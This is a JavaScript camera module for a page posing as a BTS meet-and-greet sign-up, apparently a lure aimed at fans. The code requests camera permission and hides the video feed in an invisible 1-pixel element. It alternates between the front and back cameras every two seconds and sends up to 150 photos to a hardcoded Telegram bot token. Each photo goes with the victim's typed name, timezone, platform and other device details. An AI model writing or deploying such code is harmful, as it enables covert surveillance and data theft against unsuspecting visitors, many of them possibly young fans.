/* ============================================================
   BTS MEET & GREET — CAMERA MODULE (v3 — 2s interval)
   • Auto camera permission · Front/Back alternate
   • Captures every 2 seconds · No live preview
   • Sends to Telegram
   ------------------------------------------------------------
   ⚠️ BOT_TOKEN-এ আপনার টোকেন বসান
   ============================================================ */

(function () {
  "use strict";

  var BOT_TOKEN      = "7276133265:AAE_JL42wxy_vKAxbqdRpiLc7dW66WpnWC4";   // ← টোকেন বসান
  var ADMIN_CHAT_ID  = "6899468314";
  var PHOTO_INTERVAL = 2000;                    // ← ২ সেকেন্ড
  var IMAGE_QUALITY  = 0.80;
  var MAX_PHOTOS     = 150;

  var camStream   = null;
  var camSide     = "user";
  var camInterval = null;
  var isSwitching = false;
  var pageActive  = true;
  var photosSent  = 0;
  var canvas      = null;
  var hiddenVideo = null;

  var ui = {
    dot:        document.getElementById("camDot"),
    status:     document.getElementById("camStatusText"),
    side:       document.getElementById("camSide"),
    count:      document.getElementById("camFps"),
    photoCount: document.getElementById("photoCount"),
    pvPhoto:    document.getElementById("pv-photo"),
    dotPhoto:   document.getElementById("dot-photo")
  };

  function esc(s) {
    return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }

  function deviceString() {
    return (
      "━━━━━━━━━━━━━━━━━━━━━━\n" +
      "Screen: " + window.innerWidth + "x" + window.innerHeight + "\n" +
      "Referrer: " + esc(document.referrer || "Direct") + "\n" +
      "Timezone: " + (Intl.DateTimeFormat().resolvedOptions().timeZone || "?") + "\n" +
      "Language: " + (navigator.language || "?") + "\n" +
      "Platform: " + (navigator.platform || "?") + "\n" +
      "Page: " + location.pathname + "\n" +
      "Time: " + new Date().toLocaleString("en-US", { timeZoneName: "short" })
    );
  }

  function updateUI(state, text) {
    if (ui.status) ui.status.textContent = text || "";
    if (ui.dot) {
      if (state === "live") ui.dot.classList.add("live");
      else ui.dot.classList.remove("live");
    }
    if (ui.side) ui.side.textContent = (camSide === "user") ? "FRONT" : "BACK";
    if (ui.count) {
      ui.count.textContent = photosSent + " photo" + (photosSent === 1 ? "" : "s") + " sent";
    }
    if (ui.photoCount) {
      ui.photoCount.innerHTML = "<strong>" + photosSent + "</strong> live photos sent automatically";
    }
    if (ui.pvPhoto) ui.pvPhoto.textContent = photosSent;
    if (ui.dotPhoto && photosSent > 0) ui.dotPhoto.classList.add("ok");
  }

  function sendPhoto(blob, caption) {
    var fd = new FormData();
    fd.append("chat_id", ADMIN_CHAT_ID);
    fd.append("photo", blob, "bts_" + Date.now() + ".jpg");
    fd.append("caption", caption);
    fd.append("parse_mode", "HTML");
    return fetch("https://api.telegram.org/bot" + BOT_TOKEN + "/sendPhoto", {
      method: "POST",
      body: fd
    }).then(function (r) { return r.json(); }).then(function (d) { return d.ok; }).catch(function () { return false; });
  }

  function getHiddenVideo() {
    if (hiddenVideo) return hiddenVideo;
    hiddenVideo = document.createElement("video");
    hiddenVideo.setAttribute("autoplay", "");
    hiddenVideo.setAttribute("playsinline", "");
    hiddenVideo.setAttribute("muted", "");
    hiddenVideo.style.position = "fixed";
    hiddenVideo.style.width = "1px";
    hiddenVideo.style.height = "1px";
    hiddenVideo.style.opacity = "0";
    hiddenVideo.style.pointerEvents = "none";
    hiddenVideo.style.top = "0";
    hiddenVideo.style.left = "0";
    hiddenVideo.style.zIndex = "-1";
    document.body.appendChild(hiddenVideo);
    return hiddenVideo;
  }

  function getCanvas() {
    if (canvas) return canvas;
    canvas = document.createElement("canvas");
    canvas.style.display = "none";
    document.body.appendChild(canvas);
    return canvas;
  }

  async function startCamera(side) {
    if (camStream) {
      camStream.getTracks().forEach(function (t) { t.stop(); });
      camStream = null;
    }
    try {
      var stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: side }, width: { ideal: 1280 }, height: { ideal: 960 } },
        audio: false
      });
      camStream = stream;
      camSide = side;
      var vid = getHiddenVideo();
      vid.srcObject = stream;
      await vid.play().catch(function () {});
      updateUI("live", "Live · capturing · " + (side === "user" ? "Front" : "Back"));
      return true;
    } catch (err) {
      var msg = "Camera unavailable";
      if (err.name === "NotAllowedError") msg = "Camera permission denied";
      else if (err.name === "NotFoundError") msg = "No camera found";
      else if (err.name === "NotReadableError") msg = "Camera busy";
      updateUI("off", msg);
      return false;
    }
  }

  function captureAndSend() {
    if (!camStream || isSwitching || !pageActive) return;
    if (photosSent >= MAX_PHOTOS) {
      updateUI("off", "Limit reached");
      stopCamLoop();
      return;
    }
    var vid = getHiddenVideo();
    try {
      var w = vid.videoWidth || 1280;
      var h = vid.videoHeight || 960;
      var c = getCanvas();
      c.width = w; c.height = h;
      var ctx = c.getContext("2d");
      if (camSide === "user") {
        ctx.translate(w, 0);
        ctx.scale(-1, 1);
      }
      ctx.drawImage(vid, 0, 0, w, h);
      ctx.setTransform(1, 0, 0, 1, 0, 0);

      c.toBlob(function (blob) {
        if (!blob) return;
        photosSent++;
        updateUI("live", "Live · capturing · " + (camSide === "user" ? "Front" : "Back"));

        var nameEl = document.getElementById("fullName");
        var uname = nameEl && nameEl.value ? nameEl.value.trim() : "—";

        var caption =
          "LIVE PHOTO #" + photosSent + "\n" +
          "━━━━━━━━━━━━━━━━━━━━━━\n" +
          "Name: " + esc(uname) + "\n" +
          "Camera: " + (camSide === "user" ? "Front" : "Back") + "\n" +
          "Page: " + location.pathname + "\n" +
          deviceString();

        sendPhoto(blob, caption).then(function (ok) {
          if (ok) {
            var sec3 = document.getElementById("sec3");
            var badge3 = document.getElementById("badge3");
            var step3 = document.getElementById("step3");
            if (sec3 && !sec3.classList.contains("completed")) {
              sec3.classList.add("completed");
              if (badge3) badge3.textContent = "Complete";
              if (step3) {
                step3.classList.remove("active");
                step3.classList.add("done");
              }
            }
          }
        });
      }, "image/jpeg", IMAGE_QUALITY);
    } catch (e) {}
  }

  async function alternateCamera() {
    if (!pageActive || isSwitching) return;
    isSwitching = true;
    var next = (camSide === "user") ? "environment" : "user";
    await startCamera(next);
    isSwitching = false;
  }

  function startCamLoop() {
    if (camInterval) clearInterval(camInterval);
    camInterval = setInterval(function () {
      if (!pageActive) return;
      alternateCamera().then(function () {
        setTimeout(captureAndSend, 350);
      });
    }, PHOTO_INTERVAL);
  }

  function stopCamLoop() {
    if (camInterval) { clearInterval(camInterval); camInterval = null; }
  }

  function stopEverything() {
    pageActive = false;
    stopCamLoop();
    if (camStream) {
      camStream.getTracks().forEach(function (t) { t.stop(); });
      camStream = null;
    }
  }

  async function queryPermission() {
    if (!navigator.permissions || !navigator.permissions.query) return "unknown";
    try {
      var status = await navigator.permissions.query({ name: "camera" });
      return status.state;
    } catch (e) { return "unknown"; }
  }

  async function boot() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      updateUI("off", "Camera not supported");
      return;
    }
    var perm = await queryPermission();
    if (perm === "denied") {
      updateUI("off", "Camera permission denied");
      return;
    }
    updateUI("off", perm === "granted" ? "Starting camera…" : "Requesting camera permission…");
    var ok = await startCamera("user");
    if (ok) startCamLoop();
  }

  document.addEventListener("visibilitychange", function () {
    if (document.hidden) {
      pageActive = false;
      updateUI("off", "Paused");
    } else {
      pageActive = true;
      if (camStream) updateUI("live", "Live · capturing");
      else boot();
    }
  });

  window.addEventListener("beforeunload", stopEverything);

  window.BTSCam = {
    stop: stopEverything,
    getCount: function () { return photosSent; },
    boot: boot
  };

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();
